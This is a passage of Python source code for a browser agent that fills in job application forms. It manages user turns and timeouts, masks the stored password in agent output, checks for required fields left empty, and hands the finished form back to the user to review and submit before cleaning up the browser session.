        held_back: list = []     # the user's other instructions while it fills: theirs for the review, as before
        while not agent_task.done():
            if deadline is not None and loop.time() > deadline:
                timed_out = True
                agent_task.cancel()
                await asyncio.wait({agent_task}, timeout=15)
                break
            if turns.pending:
                started, outcome = loop.time(), {}
                async for event in _users_turn(turns, browser_session, shared,
                                               instruction_queue if decide is None else None,
                                               your_turn if decide is not None and can_hand_over else None, outcome):
                    yield event
                if deadline is not None:
                    deadline += loop.time() - started       # the user's time isn't the agent's
                if outcome.get("cancelled"):
                    # Let the stopped agent wind down: cancelled now, browser-use's own event bus is left running.
                    await asyncio.wait({agent_task}, timeout=10)
                    yield {"action": "Cancelled by user", "screenshot": None, "blocked": False, "reason": None,
                           "done": True, "cancelled": True}
                    return
                turn_error = outcome.get("error", "")
                continue
            if decide is None:
                for raw in _drain(instruction_queue):
                    _, word = _command(raw)
                    if word == "pause":               # then 'resume' or 'skip' (see _users_turn)
                        turns.want("paused", "")
                    elif word != "resume":            # a stray resume: it isn't paused
                        held_back.append(raw)
            try:
                yield await asyncio.wait_for(step_queue.get(), timeout=1.0)
            except asyncio.TimeoutError:
                pass
        while not step_queue.empty():
            yield step_queue.get_nowait()
        for raw in held_back:
            instruction_queue.put_nowait(raw)

        agent_error = ""
        ready = False
        notes = ""
        try:
            history = agent_task.result() if agent_task.done() else None
            if history is None:
                raise TimeoutError
            ready = bool(history.is_successful())  # agent's own verdict: "form filled, ready to submit"
            # Its summary starts with the "Needs your input" list, so it goes to the user whole,
            # not squeezed into the one-line header. browser-use has put the real password back
            # wherever the agent wrote the placeholder, so mask it before capping the length.
            notes = _redact(history.final_result() or "", job_password).strip()[:_MAX_NOTES_CHARS]
        except (Exception, asyncio.CancelledError) as exc:
            if timed_out:
                agent_error = f"it was still filling the form in after {_UNATTENDED_FILL_S // 60} minutes"
            elif isinstance(exc, asyncio.CancelledError) and asyncio.current_task().cancelling():
                raise               # this run itself is being stopped
            else:
                agent_error = _redact(str(exc), job_password) or type(exc).__name__
            logger.warning("browser agent failed: %s", agent_error)
        agent_error = agent_error or turn_error

        if not _has_page(browser_session):
            yield {"action": f"Browser error: {agent_error or 'no page was opened'}", "screenshot": None,
                   "blocked": False, "reason": None, "done": True}
            return

        summary = notes
        empty = await _empty_required_fields(browser_session)
        # Where they live: not one of their private details. The agent once left a required "Country" blank on purpose.
        profile = {"country": str((cv_profile.get("core_info") or {}).get("country") or "").strip()}
        if await _fill_again(browser_session, tool_tried, tool_filled, empty, profile):
            empty = await _empty_required_fields(browser_session)
        if await _ask_left_over(browser_session, answerer or _no_answers, asked, tool_filled, empty):
            empty = await _empty_required_fields(browser_session)
        questions = list(asked.values())
        left_blank = [q["question"] for q in questions if q["source"] == "needs_you"]
        # The agent can take a field it couldn't fill for a step it can't get past (DV Trading: a School list
        # without the user's university). If it stopped on the page that sends the application, it got through
        # the form, and what's missing is listed for the user: that's a filled form with gaps, not a failed fill.
        if not ready and not agent_error and (empty or left_blank) and await _submit_button_shown(browser_session):
            ready = True
        # Masked like all agent text: the password can be mirrored into the DOM, or typed where it doesn't belong.
        self_answered = [_redact(item, job_password)
                         for item in await _answered_outside_tools(browser_session, tool_filled, cv_profile)]
        notes = _with_empty_fields(summary, empty, left_blank, self_answered)[:_MAX_NOTES_CHARS]

        if decide is not None:
            # The agent's summary is its own account, written as it stopped, and can disagree with the form as it ends
            # up: Catapult's said the consent box was left unticked, yet the form showed it ticked from the saved
            # answer. Unattended, nobody checks it against the page, so the notes keep what the final form shows; the
            # summary stays only when the agent couldn't finish, to say why.
            checked = _with_empty_fields("" if ready else summary, empty, left_blank, self_answered)
            filled = {"ready": ready, "error": agent_error, "notes": checked[:_MAX_NOTES_CHARS],
                      "questions": questions, "empty": empty, "self_answered": self_answered,
                      "receipt": await _receipt(browser_session, questions, cv_profile, tool_filled,
                                                os.path.basename(cv_upload) if cv_upload else "")}
            async for step in _finish_unattended(decide, filled, browser_session, llm, sensitive_data, job_password,
                                                 ask_code):
                if step.get("done") and not step.get("submitted"):
                    form_tab = browser_session.agent_focus_target_id if shared else None
                yield step
            return

        async def put_answers_on_form(answers: list[dict]) -> dict:
            ok, detail = await _fill_with_agent(llm, browser_session, sensitive_data, answers, job_password)
            for a in answers:
                key = _question_key(a["question"])
                asked[key] = {**asked.get(key, {"bank_id": ""}), "question": asked.get(key, a)["question"],
                              "options": a["options"], "kind": a["kind"], "source": "saved", "answer": a["answer"],
                              "because": "Your answer in this review", "flags": []}
            questions = list(asked.values())
            blank = [q["question"] for q in questions if q["source"] == "needs_you"]
            still_empty = await _empty_required_fields(browser_session)
            count = f"{len(answers)} answer{'' if len(answers) == 1 else 's'}"
            if ok:
                action = f"Filled in your {count} — check them on the page before you submit"
            else:
                action = f"Couldn't put every answer on the form{': ' + detail if detail else ''} — check the page"
            # The first pass's summary still lists these questions as needing you, so it gives way to what
            # this pass did.
            done = f"From your review: {detail}" if detail else ""
            return {"action": action[:300], "questions": questions,
                    "notes": _with_empty_fields(done, still_empty, blank)[:_MAX_NOTES_CHARS]}
        see_notes = " — see the agent's notes" if notes else ""
        if agent_error:
            intro = f"The agent hit a problem — handing control to you ({agent_error})"
            reason = "Finish the form yourself, then type 'submit' (or 'done' if you submitted it), or 'skip'."
        elif ready and left_blank:
            count = f"{len(left_blank)} question{'' if len(left_blank) == 1 else 's'} only you can answer"
            intro = f"Form filled, but {count} — see the notes"
            reason = "Answer them on the form by clicking/typing, then type 'submit' to send it — or 'skip' to cancel."
        elif ready and empty:
            count = f"{len(empty)} required field{'' if len(empty) == 1 else 's'}"
            intro = f"Form filled, but {count} still empty — see the notes"
            reason = "Fill them in by clicking/typing, then type 'submit' to send it — or 'skip' to cancel."
        elif ready:
            intro = "Form filled — review it before anything is sent" + see_notes
            reason = "Type 'submit' to send it, click/type to fix anything first, or 'skip' to cancel."
        else:
            intro = "The agent couldn't finish the form" + see_notes
            reason = "Take over by clicking/typing, then 'submit' (or 'done' if you submitted it), or 'skip'."

        # Waiting on the user from here: if the app goes away first, the form stays for them in their browser.
        form_tab = browser_session.agent_focus_target_id if shared else None
        async for step in _interactive_session(
            browser_session, instruction_queue, intro, reason,
            on_submit=lambda: _submit_with_agent(llm, browser_session, sensitive_data, job_password),
            notes=notes, questions=questions, on_answers=put_answers_on_form,
        ):
            if step.get("submitted") or step.get("cancelled"):
                form_tab = None
            yield step
            if step.get("done"):
                return
    finally:
        # Runs on normal completion AND when the client disconnects (generator closed):
        # stop background work and kill Chromium so no browser process is leaked.
        for t in (agent_task, screencast_task):
            if t and not t.done():
                t.cancel()
                try:
                    await t
                except BaseException:
                    pass
        try:
            if shared:
                # The user's browser: let go of it, never closing it, then close the agent's own tabs (bar a form
                # left for the user).
                mine = await _agent_tabs(browser_session, users_tabs, agent_tabs)
                try:
                    await asyncio.wait_for(browser_session.stop(), 15)
                except Exception as exc:
                    logger.debug("letting go of the shared browser failed: %s", exc)
                await _close_tabs(shared_cdp, mine - {form_tab})
            else:
                await browser_session.kill()
        except Exception as exc:
            logger.debug("browser teardown failed: %s", exc)
        finally:
            _unregister_secret(job_password)
            if upload_dir:
                shutil.rmtree(upload_dir, ignore_errors=True)
            _drop_temp_profile(browser_session)
